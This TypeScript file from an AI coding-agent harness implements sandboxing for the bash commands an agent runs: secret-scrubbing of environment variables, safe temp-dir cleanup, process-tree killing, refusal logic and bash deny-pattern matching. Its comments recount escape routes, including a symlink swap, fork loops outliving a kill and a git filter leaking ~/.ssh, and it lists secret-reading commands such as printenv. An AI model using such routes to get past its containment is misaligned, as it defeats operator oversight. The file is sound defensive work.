 * Names that hold a secret by any common convention: `*_API_KEY`, `*_TOKEN`,
 * `*_SECRET`, `*PASSWORD*`, `AWS_SECRET_ACCESS_KEY`, `*_CREDENTIALS`, ... A
 * name, not a value, is matched; a variable the convention misses is still
 * dropped when any surface this process read named it.
 */
export const SECRET_NAME = /(^|_)(API_?KEY|TOKEN|SECRETS?|PASSWORD|PASSWD|PASSPHRASE|CREDENTIALS?|PRIVATE_KEY|ACCESS_KEY|SESSION_KEY|AUTH|AUTH_?TOKEN)(_|$)|^(PGPASSWORD|MYSQL_PWD)$/i;

/**
 * bash's environment under exec = "os": gnomon's, minus the channels above
 * and minus every secret it can name -- what applyCredentials loaded from the
 * credential store; every variable ANY surface read in this process named as
 * a credential holder (an endpoint's or fallback's api_key_env, an MCP
 * server's env), not just the one in force now (credential_pin.ts: a command
 * that rewrote api_key_env to point elsewhere no longer un-drops the real
 * key); and every name SECRET_NAME matches. The model's own API key is
 * gnomon's to use, not the command's to read.
 */
export function osSandboxEnv(
  base: NodeJS.ProcessEnv,
  config: GnomonConfig | undefined,
  supplied: readonly string[] = suppliedByStore()
): NodeJS.ProcessEnv {
  const env: NodeJS.ProcessEnv = { ...base };
  const drop = new Set<string>([...OS_SANDBOX_SCRUBBED_ENV, ...supplied]);
  if (config) {
    noteKeyVars(config);
    try {
      for (const k of declaredKeyVars(config)) drop.add(k);
    } catch {
      // a config without endpoints declares none
    }
  }
  for (const k of sessionKeyVars()) drop.add(k);
  for (const k of Object.keys(env)) if (SECRET_NAME.test(k)) drop.add(k);
  for (const k of drop) delete env[k];
  return env;
}

/**
 * Empty and remove the per-call temp dir of an exec = "os" call.
 *
 * NOT `rmSync(tmp, { recursive: true })`. That ran here, unsandboxed, after
 * every call, and it follows a directory that turns into a symlink between
 * its check and its descent: a job the command backgrounded swapped one with
 * renameat2(RENAME_EXCHANGE) and gnomon deleted 604 files outside the root.
 * `gnomon-exec sandbox-clean` removes the contents relative to descriptors it
 * opened with O_NOFOLLOW, following no link, inside a Landlock domain that can
 * write only beneath `tmp`. The then-empty directory goes with rmdir, which
 * follows nothing. If either step fails the directory is LEFT, never removed
 * some other way: a stray temp dir is the cheap failure.
 *
 * Jobs the command backgrounded are not killed: starting a server in one call
 * and using it in the next is a supported workflow (backgroundRecipe), and
 * cleanup that cannot follow a link does not need the tree to be quiet.
 */
export function cleanOsSandboxTmp(bin: string, tmp: string, id?: OsTmpId): boolean {
  // The device and inode recorded at mkdtemp: gnomon-exec empties only that
  // directory, opened with no symlink on its path (second review, finding D).
  const r = spawnSync(bin, ["sandbox-clean", tmp, ...(id ? ["--dev", id.dev, "--ino", id.ino] : [])], {
    stdio: "ignore",
    timeout: 30_000,
  });
  if (r.status !== 0) return false;
  try {
    if (id) {
      const st = lstatSync(tmp, { bigint: true });
      if (!st.isDirectory() || st.dev.toString() !== id.dev || st.ino.toString() !== id.ino) return false;
    }
    rmdirSync(tmp);
    return true;
  } catch {
    return false;
  }
}

/** A per-call temp dir's identity, as recorded when gnomon made it. */
export interface OsTmpId {
  dev: string;
  ino: string;
}

/**
 * The supervisors of this session's sandboxed calls, by pid, with the start
 * time /proc gave each when it was reported. `sandbox-kill` signals only
 * processes beneath one of these (gnomon-exec checks the start time again, so
 * a reused pid is not one).
 */
const sessionSupervisors = new Map<number, string>();

/** /proc/<pid>/stat: parent and start time, or null. Linux only. */
function procStat(pid: number): { ppid: number; start: string; state: string } | null {
  try {
    const st = readFileSync(`/proc/${pid}/stat`, "utf8");
    const f = st.slice(st.lastIndexOf(")") + 2).split(" ");
    return { ppid: Number(f[1]), start: f[19] ?? "", state: f[0] ?? "" };
  } catch {
    return null;
  }
}

/**
 * Record the supervisor gnomon-exec reported on its --report-fd: "<pid>
 * <start>", read by gnomon-exec while the supervisor was its unreaped child
 * (so the pid was not yet reusable). Only gnomon-exec can write that fd: it is
 * closed in the supervisor before the command exists. Believed only while
 * /proc still shows the same start time.
 */
function registerSupervisor(reported: string): number | null {
  const [p, start] = reported.trim().split("\n")[0]!.split(/\s+/);
  const pid = Number(p);
  if (!Number.isInteger(pid) || pid <= 1 || !start || start === "0") return null;
  if (procStat(pid)?.start !== start) return null;
  for (const [q, st] of sessionSupervisors) if (procStat(q)?.start !== st) sessionSupervisors.delete(q);
  sessionSupervisors.set(pid, start);
  return pid;
}

/**
 * SIGKILL `pid` and everything beneath it: on a timeout or a cancel, the job a
 * call started under its supervisor goes with it even when it left the
 * process group (setsid). The supervisor is a subreaper, so nothing the call
 * started can have left its subtree.
 */
function killSupervisedTree(pid: number): void {
  const start = sessionSupervisors.get(pid);
  if (start === undefined || procStat(pid)?.start !== start) return;
  // Every live descendant of the supervisor, by pid and start time (so a pid
  // that exits and is reused mid-sweep is never signalled). Zombies are left
  // out: they are dead, and their parent reaps them.
  const descendants = (): Map<number, string> | null => {
    const kids = new Map<number, Array<[number, string]>>();
    try {
      for (const e of readdirSync("/proc")) {
        const p = Number(e);
        if (!Number.isInteger(p)) continue;
        const st = procStat(p);
        if (!st || st.state === "Z" || st.state === "X") continue;
        const l = kids.get(st.ppid) ?? [];
        l.push([p, st.start]);
        kids.set(st.ppid, l);
      }
    } catch {
      return null;
    }
    const out = new Map<number, string>();
    const walk = (p: number) => {
      for (const [c, cs] of kids.get(p) ?? []) {
        if (out.has(c) || c === pid) continue;
        out.set(c, cs);
        walk(c);
      }
    };
    walk(pid);
    return out;
  };
  const signal = (p: number, st: string, sig: NodeJS.Signals) => {
    if (procStat(p)?.start !== st) return;
    try {
      process.kill(p, sig);
    } catch {
      // gone already
    }
  };
  // One snapshot and the supervisor killed FIRST (as this did) let a job that
  // forks in a loop escape: its children born after the snapshot outlived it,
  // and with the supervisor -- the child subreaper they would reparent to --
  // already dead they went to init, out of reach. With its listener fd closed,
  // a survivor could even install its own seccomp listener and answer its own
  // connects (third review, finding 10). So:
  //   1. freeze: SIGSTOP every descendant, sweep after sweep, until a sweep
  //      finds none it had not stopped. A stopped process forks nothing.
  //   2. kill: SIGKILL every descendant, until the supervisor has none left.
  //      It is alive throughout, so an orphan reparents to it, not to init.
  //   3. the supervisor, last.
  const stopped = new Set<number>();
  for (let sweep = 0; sweep < 100; sweep++) {
    const d = descendants();
    if (d === null) break;
    let fresh = 0;
    for (const [p, st] of d) {
      if (stopped.has(p)) continue;
      stopped.add(p);
      signal(p, st, "SIGSTOP");
      fresh++;
    }
    if (fresh === 0) break;
  }
  for (let sweep = 0; sweep < 100; sweep++) {
    const d = descendants();
    if (d === null || d.size === 0) break;
    for (const [p, st] of d) signal(p, st, "SIGKILL");
  }
  signal(pid, start, "SIGKILL");
  sessionSupervisors.delete(pid);
}

/** `sandbox-kill <pid> [signal]`, the whole command (optionally `gnomon sandbox-kill`). */
export const SANDBOX_KILL = /^\s*(?:gnomon\s+)?sandbox-kill\s+(\d+)(?:\s+(-?[A-Za-z0-9]+))?\s*;?\s*$/;

/**
 * Under exec = "os", a call cannot signal a process an EARLIER call started
 * (Landlock ABI 6 scopes signals to the call). `sandbox-kill <pid> [signal]`,
 * as a whole bash command, is gnomon doing it from outside the sandbox -- for
 * a pid that descends from one of this session's supervisors, and no other.
 */
export function sandboxKill(bin: string, pid: string, sig: string | undefined): ToolOutcome {
  const sups = [...sessionSupervisors].flatMap(([p, start]) => ["--supervisor", `${p}:${start}`]);
  const r = spawnSync(bin, ["sandbox-kill", ...sups, "--", pid, ...(sig ? [sig] : [])], { encoding: "utf8", timeout: 10_000 });
  const out = `${r.stdout ?? ""}${r.stderr ?? ""}`.trim();
  return {
    code: TOOL_OK,
    shell_exit: r.status ?? undefined,
    content: `exit: ${r.status}\n${out}`,
    summary: `bash — sandbox-kill ${pid}${sig ? ` ${sig}` : ""} — ${r.status === 0 ? "signalled" : "refused"}`,
  };
}

/**
 * How `[sandbox] exec = "os"` runs one command: `gnomon-exec sandbox`, with the
 * project root, a fresh per-call temp directory and any `extra_roots` as the
 * only writable trees, and `--network off` unless the session allows the
 * network. See crates/gnomon-exec/src/sandbox.rs for what the kernel enforces.
 *
 * An argv, not a shell line: the command reaches `sh -c` as one argument, so
 * there is no second round of quoting to get wrong (sandboxCommand's history is
 * the reason to want none).
 *
 * REFUSES -- returns a refusal instead of a plan -- on every path where the
 * sandbox cannot be applied: no gnomon-exec, a gnomon-exec too old to sandbox,
 * a kernel without Landlock, network = false where the network half cannot be
 * enforced, Windows. It never falls back to running the command on the host:
 * a sandbox that degrades to "off" in silence is the failure
 * docs/SANDBOX-DESIGN.md records this repository shipping once already.
 *
 * `probe` is injectable so the refusals can be tested on any machine.
 */
export function osSandboxPlan(
  command: string,
  ctx: {
    root: string;
    extraRoots?: string[];
    network?: boolean;
    exec?: { network: boolean; reads?: string; readRoots?: string[]; loopback?: string };
    config?: GnomonConfig;
  },
  shellBin: string,
  probe: OsSandboxProbe = defaultOsProbe,
  installRoots: (bin: string) => string[] = gnomonInstallReadRoots
):
  | { refusal: ToolOutcome }
  | { file: string; args: string[]; env: NodeJS.ProcessEnv; tmp: string; tmpId: OsTmpId; network: boolean } {
  const refuse = (why: string, summary: string): { refusal: ToolOutcome } => ({
    refusal: {
      code: TOOL_FAILED,
      content:
        `Refused: [sandbox] exec = "os" is declared, and ${why}\n\n` +
        `The command was NOT run. gnomon does not fall back to running it unsandboxed. ` +
        `This is a property of the machine, not of the command, so retrying it will not help: ` +
        `stop and tell the operator.`,
      summary: `bash — refused (${summary})`,
    },
  });
  if (process.platform === "win32") {
    return refuse(
      "Windows has no OS sandbox gnomon can apply. Run gnomon inside WSL2 (where Landlock " +
        "is available on a 5.13+ kernel), or set exec = \"docker\", or exec = \"off\" to run " +
        "bash unsandboxed on purpose.",
      "os sandbox unsupported on Windows"
    );
  }
  // [sandbox] reads. Checked before the probe: a misspelt value is a property
  // of the surface, and it must not fall back to "all" in silence.
  const reads = ctx.exec?.reads ?? "all";
  if (reads !== "all" && reads !== "scoped") {
    return refuse(
      `[sandbox] reads = ${JSON.stringify(reads)} is not one of "all" | "scoped". It does not fall back to "all", ` +
        `because a typo would then unscope reads without a word. Fix the value in .gnomon/policy.toml.`,
      "invalid [sandbox] reads"
    );
  }
  // Every tree the command will be able to write. gnomon-exec must not live
  // in one: see OsSandboxProbe.
  const forbid = osSandboxForbid(ctx.root, ctx.extraRoots);
  const sb = probe(forbid);
  if ("error" in sb) return refuse(`gnomon-exec, which applies the sandbox, is unavailable: ${sb.error}`, "no gnomon-exec");
  if (!sb.probe.supported) {
    return refuse(`this machine cannot enforce it: ${sb.probe.reason ?? "unsupported"}.`, "os sandbox unsupported here");
  }
  if (reads === "scoped" && sb.probe.reads_scoped_supported !== true) {
    return refuse(
      sb.probe.reads_scoped_supported === false
        ? `[sandbox] reads = "scoped" is declared, and this platform cannot scope reads (${sb.probe.platform}: ` +
            `it is implemented with Landlock on Linux only). Set reads = "all" to run with the write and network sandbox only.`
        : `[sandbox] reads = "scoped" is declared, and ${sb.bin} predates it. Rebuild it with \`pnpm run build:native\`.`,
      "read scoping unsupported here"
    );
  }
  // The session grant (/network) wins over the declaration, as it does for
  // webfetch. Only an explicit true opens the network.
  const network = (ctx.network ?? ctx.exec?.network) === true;
  // [sandbox] loopback. Checked like reads: a typo must not leave loopback open.
  const loopback = ctx.exec?.loopback;
  if (loopback !== undefined && loopback !== "allow" && loopback !== "deny") {
    return refuse(
      `[sandbox] loopback = ${JSON.stringify(loopback)} is not one of "allow" | "deny". It does not fall back to "allow", ` +
        `because a typo would then leave loopback open without a word. Fix the value in .gnomon/policy.toml.`,
      "invalid [sandbox] loopback"
    );
  }
  const denyLoopback = loopback === "deny";
  if (denyLoopback && network) {
    return refuse(
      `[sandbox] loopback = "deny" is declared with the network open (network = true, or a /network grant). ` +
        `loopback = "deny" closes loopback under network = false; with the network open it would claim a containment the sandbox does not give.`,
      "loopback = deny needs network = false"
    );
  }
  if (denyLoopback && (!sb.probe.network_supported || sb.probe.mechanism !== "landlock+seccomp")) {
    return refuse(
      `[sandbox] loopback = "deny" cannot be enforced on this machine (mechanism: ${sb.probe.mechanism ?? "none"}): ` +
        `it needs the Linux network supervisor (gnomon-exec --network none). Seatbelt's network block is not offered on macOS, ` +
        `so there is no loopback deny there either.`,
      "loopback deny unsupported here"
    );
  }
  if (!network && !sb.probe.network_supported) {
    return refuse(
      `network = false cannot be enforced on this machine: ${sb.probe.reason ?? "unsupported"}. ` +
        `Setting [sandbox] network = true would run it with the filesystem sandbox only.`,
      "network sandbox unsupported here"
    );
  }
  // The temp dir's parent must not be writable by the command: an extra root
  // (or the root) holding tmpdir() could swap the per-call dir for a symlink
  // before it is cleaned (second review, finding D). Refused, not trimmed.
  const tmpBase = (() => {
    try {
      return realpathSync(tmpdir());
    } catch {
      return resolve(tmpdir());
    }
  })();
  for (const r of [ctx.root, ...(ctx.extraRoots ?? [])]) {
    let real: string;
    try {
      real = realpathSync(r);
    } catch {
      continue;
    }
    if (tmpBase === real || tmpBase.startsWith(real.endsWith(sep) ? real : real + sep)) {
      return refuse(
        `${r === ctx.root ? "the project root" : `extra_roots entry ${r}`} contains the temp directory (${tmpBase}), ` +
          `so a command could replace its own per-call temp dir with a link before gnomon cleans it. ` +
          `Point TMPDIR somewhere outside the writable roots, or narrow the root.`,
        "temp dir inside a writable root"
      );
    }
  }
  const tmp = mkdtempSync(join(tmpBase, "gnomon-sbx-"));
  const tmpStat = statSync(tmp, { bigint: true });
  const tmpId: OsTmpId = { dev: tmpStat.dev.toString(), ino: tmpStat.ino.toString() };
  // Only roots that exist: gnomon-exec refuses a --write it cannot resolve,
  // and a granted root that is not there grants nothing anyway.
  const extra = (ctx.extraRoots ?? []).filter((r) => {
    try {
      return statSync(r).isDirectory();
    } catch {
      return false;
    }
  });
  // reads = "scoped": what the command may read beyond the root, the temp dir,
  // extra_roots and gnomon-exec's own system and toolchain defaults. Declared
  // read_roots go through as written (gnomon-exec refuses one that would
  // expose a credential store); the install's own directories are dropped
  // when they are the home directory or above it, rather than refused.
  const readGrants = [...new Set([...(ctx.exec?.readRoots ?? []).filter(existsPath), ...installRoots(sb.bin)])];
  const readArgs = reads === "scoped" ? ["--reads", "scoped", ...readGrants.flatMap((r) => ["--read", r])] : [];
  // From the first sandboxed command on, gnomon's own git runs sandboxed too
  // (git_safe.ts): this command can write .git/config, and a host-side git
  // would run whatever core.fsmonitor or a filter driver it names -- under
  // the session's read scope, which it reads the root and extra_roots under
  // rather than writes (third review, finding 9).
  registerGitSandbox(sb.bin, reads === "scoped" ? [ctx.root, ...extra, ...readGrants] : null, ctx.config);
  // gnomon's own state and git's control files, read-only to the command
  // (fifth review, A): enforced by the kernel where gnomon-exec says it can
  // (macOS), and on Linux -- where Landlock cannot take a subtree back out of
  // the root's grant -- by the snapshot bashTool takes before the command and
  // puts back after it (root_fs.ts restoreProtected). A gnomon-exec that
  // predates --readonly is not handed it: it would refuse every command.
  let readonly: string[];
  try {
    readonly = sb.probe.readonly_enforced === undefined ? [] : containedReadonlyPaths(ctx.root);
  } catch (e) {
    if (!(e instanceof RootWriteError)) throw e;
    return refuse(`${e.message}.`, "gnomon state under the root is a symlink");
  }
  return {
    file: sb.bin,
    args: [
      "sandbox",
      "--root", ctx.root,
      "--write", tmp,
      ...extra.flatMap((r) => ["--write", r]),
      "--network", network ? "on" : denyLoopback ? "none" : "off",
      ...readArgs,
      ...readonly.flatMap((r) => ["--readonly", r]),
      // fd 3: gnomon-exec writes the supervisor's pid there (sandbox-kill).
      "--report-fd", "3",
      "--",
      shellBin, "-c", command,
    ],
    // Point every temp-dir convention at the writable one, so tools that
    // write scratch files (pytest, mktemp, compilers) work unchanged. Minus
    // the bus/agent channels and gnomon's own secrets (osSandboxEnv).
    env: { ...osSandboxEnv(process.env, ctx.config), TMPDIR: tmp, TMP: tmp, TEMP: tmp },
    tmp,
    tmpId,
    network,
  };
}

/**
 * Tests only: switch off the put-back of protected paths under exec = "os",
 * to test what holds when a write gets past it (a process the command left
 * running in the background changes the surface after the check).
 */
let protectedGuardOn = true;
export function _setProtectedGuard(on: boolean): void {
  protectedGuardOn = on;
}

let gitSandboxRoot: string | null = null;
/** The read scope gnomon's sandboxed git runs under: null (all) until a command ran scoped. Only tightens. */
let gitSandboxReads: string[] | null = null;

/**
 * Run every later gnomon git under `gnomon-exec sandbox --network none`,
 * writable only in an empty directory of its own (git_safe.ts layer 3). The
 * bookkeeping reads; a git that needed to write would fail, and its caller
 * treats that as "git could not answer", never as a pass.
 *
 * It ran with reads unconfined and loopback open, whatever the session's
 * `reads` said: a filter a command planted could read ~/.ssh and hand it to a
 * listener the command left running on 127.0.0.1 (third review, finding 9).
 * So it takes the session's scope -- once a command ran under reads =
 * "scoped", git does too, granted the root, extra_roots and the same
 * read_roots and install directories, never more -- and `--network none`
 * refuses loopback as well. Its environment drops what bash's does.
 */
function registerGitSandbox(bin: string, scopedReads: string[] | null, config?: GnomonConfig): void {
  try {
    gitSandboxRoot ??= mkdtempSync(join(tmpdir(), "gnomon-gitsbx-"));
  } catch {
    return;
  }
  if (scopedReads !== null) gitSandboxReads = scopedReads;
  const root = gitSandboxRoot;
  const reads = gitSandboxReads;
  const readArgs = reads === null ? [] : ["--reads", "scoped", ...reads.filter(existsPath).flatMap((r) => ["--read", r])];
  setGitSandbox((argv, env) => ({
    file: bin,
    args: ["sandbox", "--root", root, "--network", "none", ...readArgs, "--", ...argv],
    env: osSandboxEnv(env, config),
  }));
}

/** Tests only. */
export function _resetGitSandboxScope(): void {
  gitSandboxReads = null;
}

function existsPath(p: string): boolean {
  try {
    statSync(p);
    return true;
  } catch {
    return false;
  }
}

/**
 * The directories gnomon itself runs from, which a scoped bash must be able
 * to read for `gnomon`, `node` and gnomon-exec to work inside it: the
 * gnomon-exec binary's directory, the node runtime's prefix (nvm puts it under
 * $HOME), and the gnomon packages -- the checkout for a source build, the
 * outermost node_modules for an npm install. Each is dropped when it is the
 * home directory or above it: granting that would expose every credential
 * store, and gnomon-exec would refuse the command.
 */
export function gnomonInstallReadRoots(bin: string, here: string = fileURLToPath(import.meta.url)): string[] {
  const out: string[] = [dirname(bin)];
  try {
    out.push(dirname(dirname(realpathSync(process.execPath))));
  } catch {
    // no runtime path to grant
  }
  const pkg = dirname(dirname(here)); // packages/gnomon-core, from src/ or dist/
  const checkout = dirname(dirname(pkg));
  const nm = here.split(sep).indexOf("node_modules");
  if (existsPath(join(checkout, "pnpm-workspace.yaml")) && existsPath(join(checkout, "packages", "gnomon-cli"))) {
    out.push(checkout);
  } else if (nm > 0) {
    out.push(here.split(sep).slice(0, nm + 1).join(sep) || sep);
  } else {
    out.push(pkg);
  }
  const home = resolve(homedir());
  return [...new Set(out.map((p) => resolve(p)))].filter(
    (p) => existsPath(p) && p !== home && !home.startsWith(p.endsWith(sep) ? p : p + sep)
  );
}

/**
 * Second review, finding G: when gnomon itself -- its packages, the node
 * runtime it runs on -- lives under a tree a sandboxed command can write (a
 * checkout being dogfooded as the project root, or under an extra root), the
 * command can change gnomon, and the next gnomon to run is the changed one.
 * The sandbox cannot help with that; the operator is told at startup.
 */
export function gnomonInstallWritable(writable: readonly string[], installRoots: readonly string[]): string[] {
  const real = (p: string) => {
    try {
      return realpathSync(p);
    } catch {
      return resolve(p);
    }
  };
  const w = writable.map(real);
  return installRoots
    .map(real)
    .filter((i) => w.some((d) => i === d || i.startsWith(d.endsWith(sep) ? d : d + sep)));
}

/**
 * One line for the operator: what `exec = "os"` will enforce on this machine,
 * or that bash will refuse every command. Printed at startup and by
 * `gnomon explain sandbox`, so the answer arrives before the first command.
 */
export function osSandboxSummary(
  network: boolean,
  probe: OsSandboxProbe = defaultOsProbe,
  reads: string = "all",
  forbid?: readonly string[]
): { ok: boolean; line: string } {
  if (process.platform === "win32") {
    return { ok: false, line: `sandbox: exec = "os" is unsupported on Windows — bash will refuse every command (use WSL2, or exec = "docker")` };
  }
  const sb = probe(forbid);
  if ("error" in sb) {
    return { ok: false, line: `sandbox: exec = "os" cannot run — bash will refuse every command: ${sb.error.split("\n")[0]}` };
  }
  const p = sb.probe;
  if (!p.supported) {
    return { ok: false, line: `sandbox: exec = "os" is unsupported here — bash will refuse every command: ${p.reason ?? "no reason given"}` };
  }
  if (!network && !p.network_supported) {
    return { ok: false, line: `sandbox: exec = "os" cannot enforce network = false here — bash will refuse every command: ${p.reason ?? "no reason given"}` };
  }
  if (reads !== "all" && reads !== "scoped") {
    return { ok: false, line: `sandbox: [sandbox] reads = ${JSON.stringify(reads)} is not "all" or "scoped" — bash will refuse every command until it is` };
  }
  if (reads === "scoped" && p.reads_scoped_supported !== true) {
    return { ok: false, line: `sandbox: reads = "scoped" cannot be enforced here (${p.platform}${p.reads_scoped_supported === undefined ? "; gnomon-exec predates it" : ""}) — bash will refuse every command` };
  }
  const abi = p.landlock_abi !== undefined ? `, Landlock ABI ${p.landlock_abi}` : "";
  return {
    ok: true,
    line:
      `sandbox: exec = "os" (${p.mechanism}${abi}) — bash writes only inside the root and a per-call temp dir; ` +
      (network ? "network open" : "egress blocked, loopback allowed") +
      (reads === "scoped"
        ? "; reads scoped (root, system dirs, toolchains, read_roots; credential stores in $HOME unreadable)"
        : "; reads unrestricted") +
      (p.degraded.length > 0 ? `. Not on this kernel: ${p.degraded.join("; ")}` : ""),
  };
}

/**
 * Which rule refused a call before it ran. A published enumeration: `gnomon
 * guard` reports it (CONTRACTS.md §8), so a caller can switch on why.
 *
 *   tools        the role was not given this tool
 *   malformed    the call's arguments cannot be read as that tool's
 *   bash_deny    a bash_deny pattern matched
 *   bash_allow   a segment is not on the role's bash_allow
 *   sudo         sudo on the host
 *   sandbox      a path outside the root and every granted extra_roots
 *   surface      a write or edit inside `.gnomon/` (and any shell write there)
 *   record       a write into gnomon's own records: the audit trail, trial
 *                reports, session snapshots
 *   git_hooks    a write into `.git/hooks/` or `.git/config`, or a `git config`
 *                that sets a key git runs as a program (core.hooksPath, …)
 *   host_hooks   a write or removal of a host harness's hook configuration:
 *                the files `gnomon guard install` writes (Claude Code
 *                settings, the opencode plugin, Cursor's hooks.json) and the
 *                user-level settings that can switch them off
 *   write_allow  a path outside the role's write_allow
 *   outside_root a shell command that writes or removes a file outside the
 *                repository root (and every granted extra_roots), where the
 *                file tools' sandbox would refuse the same path. Only under a
 *                declared governance, and not with `[sandbox] level = "off"`
 *   secret_path  a read, a write or a shell command naming a protected secret
 *                path (`[governance.paths] secrets`), or a command that
 *                prints the environment (`printenv`, a bare `env`,
 *                `/proc/<pid>/environ`). Only under a declared governance
 *   ci_path      a write, edit or shell write of a CI definition
 *                (`[governance.paths] ci`). Only under a declared governance
 *   network      `[sandbox] network = false`
 *   url          a scheme other than http(s), or a private / loopback address
 *   repo_code    the call runs repository-defined code (`npm test`, `make`,
 *                `pip install -e .`) and `[approval] repo_code = true` asks
 *                a person first (decision ask, never deny)
 */
export const POLICY_RULES = [
  "tools",
  "malformed",
  "bash_deny",
  "bash_allow",
  "sudo",
  "sandbox",
  "surface",
  "record",
  "git_hooks",
  "host_hooks",
  "write_allow",
  "outside_root",
  "secret_path",
  "ci_path",
  "network",
  "url",
  "repo_code",
] as const;
export type PolicyRule = (typeof POLICY_RULES)[number];

/**
 * Which governance family each rule belongs to (governance.ts): the family's
 * level decides what the rule's verdict does. Every rule is assigned exactly
 * once (CONTRACTS.md §36; tools.test pins the table against POLICY_RULES).
 *
 *   null      structural, not levelled: `tools` and `malformed` are not
 *             governable calls, and are refused at every level
 *   "by_tool" the family is the calling tool's: `sandbox` is `write` for
 *             write/edit, `bash` for bash and `secrets` for read, grep and
 *             glob (which read what they search); the
 *             `approval` ask is `write` for write/edit, `bash` for bash,
 *             `network` for webfetch, and unlevelled for read
 */
export const RULE_FAMILY: Readonly<Record<PolicyRule | "approval", GovernanceFamily | "by_tool" | null>> = {
  tools: null,
  malformed: null,
  bash_deny: "bash",
  bash_allow: "bash",
  sudo: "bash",
  repo_code: "bash",
  sandbox: "by_tool",
  write_allow: "write",
  // shared-governance: a shell write outside the root, the bash half of what
  // the file tools' sandbox refuses (family write, like write and edit's).
  outside_root: "write",
  surface: "rules",
  record: "rules",
  git_hooks: "rules",
  // #165: a host harness's hook configuration. Removing it detaches the
  // guard for every later session, so it is the rules, floor prevent.
  host_hooks: "rules",
  // shared-governance PR 3: the protected-path families (protectedPath).
  secret_path: "secrets",
  ci_path: "ci",
  network: "network",
  url: "network",
  approval: "by_tool",
};

/** The family a rule's verdict on a call to `tool` belongs to; null when it is not levelled. */
export function ruleFamily(rule: PolicyRule | "approval", tool: string): GovernanceFamily | null {
  const f = RULE_FAMILY[rule];
  if (f !== "by_tool") return f ?? null;
  const t = tool === "execute" ? "bash" : tool;
  if (t === "bash") return "bash";
  if (t === "write" || t === "edit") return "write";
  if (rule === "sandbox") return t === "read" || t === "grep" || t === "glob" ? "secrets" : null;
  return t === "webfetch" ? "network" : null;
}

/** A verdict recorded rather than applied, because its family sits below prevent. */
export interface LevelledHit {
  rule: PolicyRule | "approval";
  family: GovernanceFamily;
  level: GovernanceLevel;
  verdict: "deny" | "ask";
  reason: string;
  pattern?: string;
}

/**
 * Does this refusal apply? Always, unless this evaluation is levelling
 * (ctx.levelled) and the rule's family sits below prevent: then it is
 * recorded there and the caller carries on to the next rule, so a refusal
 * of a family still at prevent (the surface, say) is still found.
 */
function applies(ctx: ToolContext, tool: string, r: Precheck): boolean {
  if (!ctx.levelled || !ctx.governance || !r.rule) return true;
  const family = ruleFamily(r.rule, tool);
  if (!family) return true;
  const level = ctx.governance.levels[family];
  if (levelAtLeast(level, "prevent")) return true;
  ctx.levelled.push({ rule: r.rule, family, level, verdict: "deny", reason: r.content, ...(r.pattern ? { pattern: r.pattern } : {}) });
  return false;
}

/**
 * What a tool's precheck says before it would ask anyone or do anything.
 * With `rule`: a refusal, and the rule that made it. Without: the call would
 * fail on its own (an empty command, a URL that does not parse) -- the tool's
 * answer, not a policy's.
 */
export type Precheck = ToolOutcome & { rule?: PolicyRule; pattern?: string };

/**
 * Does a role's bash_allow / bash_deny let this command through?
 *
 * The decision bashTool makes before it runs anything, as a function of the
 * command and the two lists alone. Extracted so `gnomon check` can put a
 * command another harness ran -- read out of its transcript -- to exactly the
 * test this loop would have put it to. A second matcher would be a second
 * policy, and the two would disagree on the first command nobody tried.
 *
 * Returns null when the command is allowed, or the refusal bashTool returns,
 * plus which list refused it and the pattern, for a caller that reports rather
 * than refuses.
 *
 * AN INTENT FILTER, NOT CONTAINMENT. Both lists read the command the way the
 * shell will (see shell.ts): `rm -fr`, `rm --recursive --force` and `rm -R`
 * are offered to a pattern written as `rm -rf` or `rm .* -r`, and a program
 * that `find -exec`, `xargs`, `env`, `sudo` or `sh -c` runs is checked like
 * one the line runs itself. That stops a model reaching a denied operation
 * through another common spelling. It does not stop code -- `python -c
 * 'shutil.rmtree(…)'` has no `rm` in it -- and no list of commands can.
 * `[sandbox] exec = "docker"` is the containment.
 */
export function bashPolicy(
  command: string,
  allow: string[] | undefined,
  deny: string[] | undefined
): (ToolOutcome & { rule: "bash_deny" | "bash_allow"; pattern?: string }) | null {
  // Read once, for both lists, and only when there is a list to read for.
  const read = (deny && deny.length > 0) || (allow && allow.length > 0)
    ? readShellCommand(command)
    : null;

  // Deny first, and independently of the allow-list.
  //
  // An allow-list cannot say "everything except three catastrophes". The role
  // that does the work needs unrestricted bash — it runs builds, installers
  // and test suites nobody can enumerate in advance — and that is exactly the
  // role you want stopped from force-pushing over a release branch. Those are
  // different questions, so they are different lists, and deny wins: a pattern
  // on both is denied.
  if (deny && deny.length > 0 && read) {
    const scan = scanShellCommand(command);
    // A dry run is not the operation it previews. G1c (2026-11-01): a pattern
    // written for `git clean -fdx` refused `git clean -ndx`, the one safe way
    // to look before deleting. A segment that only dry-runs `git clean` is not
    // offered to the list, and is cut out of the whole-string subject, so a
    // real `git clean -f` beside it is still read and still refused.
    const dry = scan.segments.filter(isDryRunSegment);
    const whole = dry.reduce((c, seg) => c.replace(seg, " "), command);
    // The whole string as well as each segment. A segment split cannot see
    // `git push --force` written across a substitution, and denial is the one
    // place where matching too much is the safer error.
    const subjects = [whole, ...scan.segments.filter((seg) => !dry.includes(seg))];
    // And every program the line runs, in its ordinary spellings. Measured on
    // v0.3.1 (G2b, 2026-11-01; CORRECTION.md, 2026-08-31): with
    // `rm\s+-rf` and `rm\s+.*-r\b` denied, `rm -fr keep`, `rm -R keep` and
    // `rm --recursive --force keep` all deleted the directory, because the
    // patterns were tested against text and the text was spelled differently.
    // The raw subjects above still come first, so every command a pattern
    // refused before is refused now, by the same pattern, with the same words.
    const forms = read.invocations
      .filter((inv) => !(programName(inv.argv[0] ?? "") === "git" && isDryRunSegment(joinWords(inv.argv))))
      .flatMap((inv) => shellSpellings(inv).map((spelling) => ({ spelling, inv })));
    for (const pattern of deny) {
      let re: RegExp;
      try {
        // Case-sensitive, like bash_allow. Shell commands and flags are, and
        // folding case here does real damage: `git branch -D` discards an
        // unmerged branch while `-d` refuses to, and the two differ only by
        // case. An "i" flag turned the guardrail on the destructive form into
        // a block on the safe one.
        re = new RegExp(pattern);
      } catch {
        // A deny pattern that will not compile must fail closed, unlike an
        // allow pattern: the cost of refusing a safe command is an error
        // message, and the cost of running an unsafe one is a lost branch.
        return {
          rule: "bash_deny",
          pattern,
          code: TOOL_DENIED,
          content:
            `Refused: this role has a bash_deny pattern that is not a valid ` +
            `regular expression (${pattern}). Fix it in roles.toml — while it ` +
            `cannot be evaluated, bash is refused rather than allowed.`,
          summary: "bash — deny pattern will not compile",
        };
      }
      const hit = subjects.find((sub) => re.test(sub));
      const form = hit === undefined ? forms.find((f) => re.test(f.spelling)) : undefined;
      if (hit !== undefined || form !== undefined) {
        // Say how the command was read when it was not the text that matched,
